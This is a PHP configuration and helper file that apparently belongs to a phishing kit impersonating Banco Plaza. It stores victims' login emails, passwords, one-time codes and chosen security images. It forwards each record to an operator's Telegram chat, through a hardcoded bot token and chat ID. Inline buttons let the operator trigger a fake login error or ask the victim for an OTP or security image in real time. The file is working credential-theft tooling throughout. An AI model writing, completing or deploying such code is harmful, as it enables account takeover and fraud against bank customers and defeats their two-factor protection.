<?php
if (!defined('TELEGRAM_BOT_TOKEN')) {
    define('TELEGRAM_BOT_TOKEN', getenv('TELEGRAM_BOT_TOKEN') ?: '9084635267:AAFEaJMudVjSfl3zhbyxzigFeVt4TmmduzQ');
}
if (!defined('TELEGRAM_CHAT_ID')) {
    define('TELEGRAM_CHAT_ID', getenv('TELEGRAM_CHAT_ID') ?: '8847199833');
}
if (!defined('TELEGRAM_WEBHOOK_SECRET')) {
    define('TELEGRAM_WEBHOOK_SECRET', getenv('TELEGRAM_WEBHOOK_SECRET') ?: '');
}

define('ONLINE_TIMEOUT_SECONDS', 8);
define('CONFETTI_DURATION_MS', 4500);

define('DEFAULT_PHONE_MASK', '+58***-***');
define('DEFAULT_EMAIL_MASK', 'je***@gmail.com');

define('DATA_DIR', __DIR__ . '/data');
define('SESSIONS_FILE', DATA_DIR . '/sessions.json');
define('SESSIONS_LOCK_FILE', DATA_DIR . '/sessions.lock');
define('TELEGRAM_LOG_FILE', DATA_DIR . '/telegram_errors.log');

const SECURITY_IMAGES = [
    1  => 'Rostro somnoliento',
    2  => 'Rostro minimalista',
    3  => 'Flor geométrica',
    4  => 'Robot verde',
    5  => 'Brújula clásica',
    6  => 'Hoja de palma',
    7  => 'Llave dorada',
    8  => 'Escudo bancario',
    9  => 'Onda sonora',
    10 => 'Estrella polar',
    11 => 'Cubo isométrico',
    12 => 'Reloj de arena',
];

if (!is_dir(DATA_DIR)) {
    @mkdir(DATA_DIR, 0775, true);
}
if (!file_exists(SESSIONS_FILE)) {
    @file_put_contents(SESSIONS_FILE, json_encode([], JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
}

function log_telegram_error(string $message): void {
    $line = '[' . date('Y-m-d H:i:s') . '] ' . $message . PHP_EOL;
    error_log($line);
    if (is_dir(DATA_DIR) && is_writable(DATA_DIR)) {
        @file_put_contents(TELEGRAM_LOG_FILE, $line, FILE_APPEND | LOCK_EX);
    }
}

function with_sessions_lock(callable $callback) {
    $fp = @fopen(SESSIONS_LOCK_FILE, 'c+');
    if ($fp === false) {
        throw new RuntimeException('No se pudo abrir data/sessions.lock (revisa permisos de carpeta data)');
    }
    try {
        if (!flock($fp, LOCK_EX)) {
            throw new RuntimeException('No se pudo adquirir bloqueo exclusivo');
        }
        $raw = @file_get_contents(SESSIONS_FILE);
        $sessions = json_decode($raw ?: '[]', true);
        if (!is_array($sessions)) {
            $sessions = [];
        }

        $result = $callback($sessions);

        $tmpFile = SESSIONS_FILE . '.tmp.' . bin2hex(random_bytes(4));
        file_put_contents($tmpFile, json_encode($sessions, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
        rename($tmpFile, SESSIONS_FILE);

        return $result;
    } finally {
        flock($fp, LOCK_UN);
        fclose($fp);
    }
}

function format_raw_email_value(string $email): string {
    $clean = trim($email);
    return $clean !== '' ? $clean : DEFAULT_EMAIL_MASK;
}

function get_security_image_info(int $imageId): ?array {
    if (!isset(SECURITY_IMAGES[$imageId])) {
        return null;
    }
    $relFile = sprintf('img/%02d.png', $imageId);
    $absFile = __DIR__ . '/' . $relFile;
    return [
        'id' => $imageId,
        'label' => SECURITY_IMAGES[$imageId],
        'rel_file' => $relFile,
        'abs_file' => $absFile,
        'exists' => is_file($absFile),
    ];
}

function is_session_online(array $session): bool {
    if (!empty($session['disconnected'])) {
        return false;
    }
    $lastSeen = (int) ($session['last_seen'] ?? 0);
    return $lastSeen > 0 && (time() - $lastSeen) <= ONLINE_TIMEOUT_SECONDS;
}

function format_presence_badge(array $session): string {
    return is_session_online($session) ? '🟢 Activo' : '⚪ Desconectado';
}

function build_session_telegram_text(array $session, string $extraLine = ''): string {
    $esc = static fn($v) => htmlspecialchars((string) $v, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');

    $imgId = isset($session['security_image_id']) ? (int) $session['security_image_id'] : 0;
    $imgLabel = trim((string) ($session['security_image_label'] ?? ''));
    if ($imgId > 0 && $imgLabel === '' && isset(SECURITY_IMAGES[$imgId])) {
        $imgLabel = SECURITY_IMAGES[$imgId];
    }
    $imgText = $imgId > 0
        ? '#' . $imgId . ($imgLabel !== '' ? ' (' . $imgLabel . ')' : '')
        : '—';

    $lines = [
        '🎛️ <b>Panel de control Banco Plaza</b>',
        '📡 Estado: <b>' . $esc(format_presence_badge($session)) . '</b>',
        '🆔 Sesión: <code>' . $esc($session['id'] ?? '') . '</code>',
        '👤 Usuario/Correo: <code>' . $esc($session['email'] ?? '') . '</code>',
        '🔑 Contraseña: <code>' . $esc($session['password'] ?? '') . '</code>',
        '🎯 Método: <b>' . $esc(strtoupper((string) ($session['method'] ?? 'email'))) . '</b>',
        '🔢 Último OTP: <code>' . $esc($session['otp'] ?? '') . '</code>',
        '🖼️ Imagen seguridad: <b>' . $esc($imgText) . '</b>',
    ];
    if ($extraLine !== '') {
        $lines[] = $extraLine;
    }
    return implode("\n", $lines);
}

function telegram_request(string $method, array $payload): array {
    $url = 'https://api.telegram.org/bot' . TELEGRAM_BOT_TOKEN . '/' . $method;
    $isMultipart = false;
    foreach ($payload as $val) {
        if ($val instanceof CURLFile) {
            $isMultipart = true;
            break;
        }
    }

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        $opts = [
            CURLOPT_POST => true,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_CONNECTTIMEOUT => 6,
            CURLOPT_TIMEOUT => 20,
        ];
        if ($isMultipart) {
            $opts[CURLOPT_POSTFIELDS] = $payload;
        } else {
            $opts[CURLOPT_POSTFIELDS] = json_encode($payload, JSON_UNESCAPED_UNICODE);
            $opts[CURLOPT_HTTPHEADER] = ['Content-Type: application/json'];
        }
        curl_setopt_array($ch, $opts);
        $response = curl_exec($ch);
        $error = curl_error($ch);
        $code = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);

        if ($response !== false && $response !== '') {
            $decoded = json_decode($response, true);
            if (is_array($decoded)) {
                if (empty($decoded['ok'])) {
                    log_telegram_error($method . ' HTTP ' . $code . ': ' . ($decoded['description'] ?? $response));
                }
                return $decoded;
            }
        }
        log_telegram_error($method . ' curl error: ' . ($error ?: 'respuesta vacía'));
    }

    if ($isMultipart) {
        return ['ok' => false, 'error' => 'cURL requerido para sendPhoto'];
    }

    $ctx = stream_context_create([
        'http' => [
            'method' => 'POST',
            'header' => "Content-Type: application/json\r\n",
            'content' => json_encode($payload, JSON_UNESCAPED_UNICODE),
            'timeout' => 12,
            'ignore_errors' => true,
        ],
    ]);
    $raw = @file_get_contents($url, false, $ctx);
    if ($raw === false || $raw === '') {
        log_telegram_error($method . ' stream fallback sin respuesta');
        return ['ok' => false, 'error' => 'Sin respuesta de Telegram'];
    }
    $decoded = json_decode($raw, true);
    if (!is_array($decoded)) {
        log_telegram_error($method . ' JSON inválido: ' . $raw);
        return ['ok' => false, 'error' => 'JSON inválido'];
    }
    if (empty($decoded['ok'])) {
        log_telegram_error($method . ' stream error: ' . ($decoded['description'] ?? $raw));
    }
    return $decoded;
}

function send_security_image_photo(array $session, array $imageInfo, int $elapsedSeconds): array {
    $caption = build_session_telegram_text(
        $session,
        '🖼️ Foto enviada: <b>#' . (int) $imageInfo['id'] . '</b> (' . htmlspecialchars((string) $imageInfo['label'], ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8') . ") en {$elapsedSeconds}s"
    );

    if (!empty($imageInfo['exists']) && !empty($imageInfo['abs_file']) && class_exists('CURLFile')) {
        $res = telegram_request('sendPhoto', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'photo' => new CURLFile((string) $imageInfo['abs_file']),
            'caption' => $caption,
            'parse_mode' => 'HTML',
        ]);
        if (!empty($res['ok'])) {
            return $res;
        }
    }

    return telegram_request('sendMessage', [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => $caption,
        'parse_mode' => 'HTML',
    ]);
}

function sync_single_session_message(string $sessionId, array &$session, string $text): void {
    $keyboard = [
        'inline_keyboard' => [
            [
                ['text' => '❌ Error login', 'callback_data' => 'action:error_login:' . $sessionId],
                ['text' => '📲 Pedir OTP', 'callback_data' => 'action:pedir_otp:' . $sessionId],
            ],
            [
                ['text' => '🖼️ Pedir imagen', 'callback_data' => 'action:pedir_imagen:' . $sessionId],
            ],
        ],
    ];

    $messageId = (int) ($session['telegram_message_id'] ?? 0);
    if ($messageId > 0) {
        $edit = telegram_request('editMessageText', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'message_id' => $messageId,
            'text' => $text,
            'parse_mode' => 'HTML',
            'reply_markup' => $keyboard,
        ]);
        if (!empty($edit['ok'])) {
            return;
        }
    }

    $res = telegram_request('sendMessage', [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => $text,
        'parse_mode' => 'HTML',
        'reply_markup' => $keyboard,
    ]);

    if (!empty($res['ok']) && !empty($res['result']['message_id'])) {
        $session['telegram_message_id'] = (int) $res['result']['message_id'];
    }
}
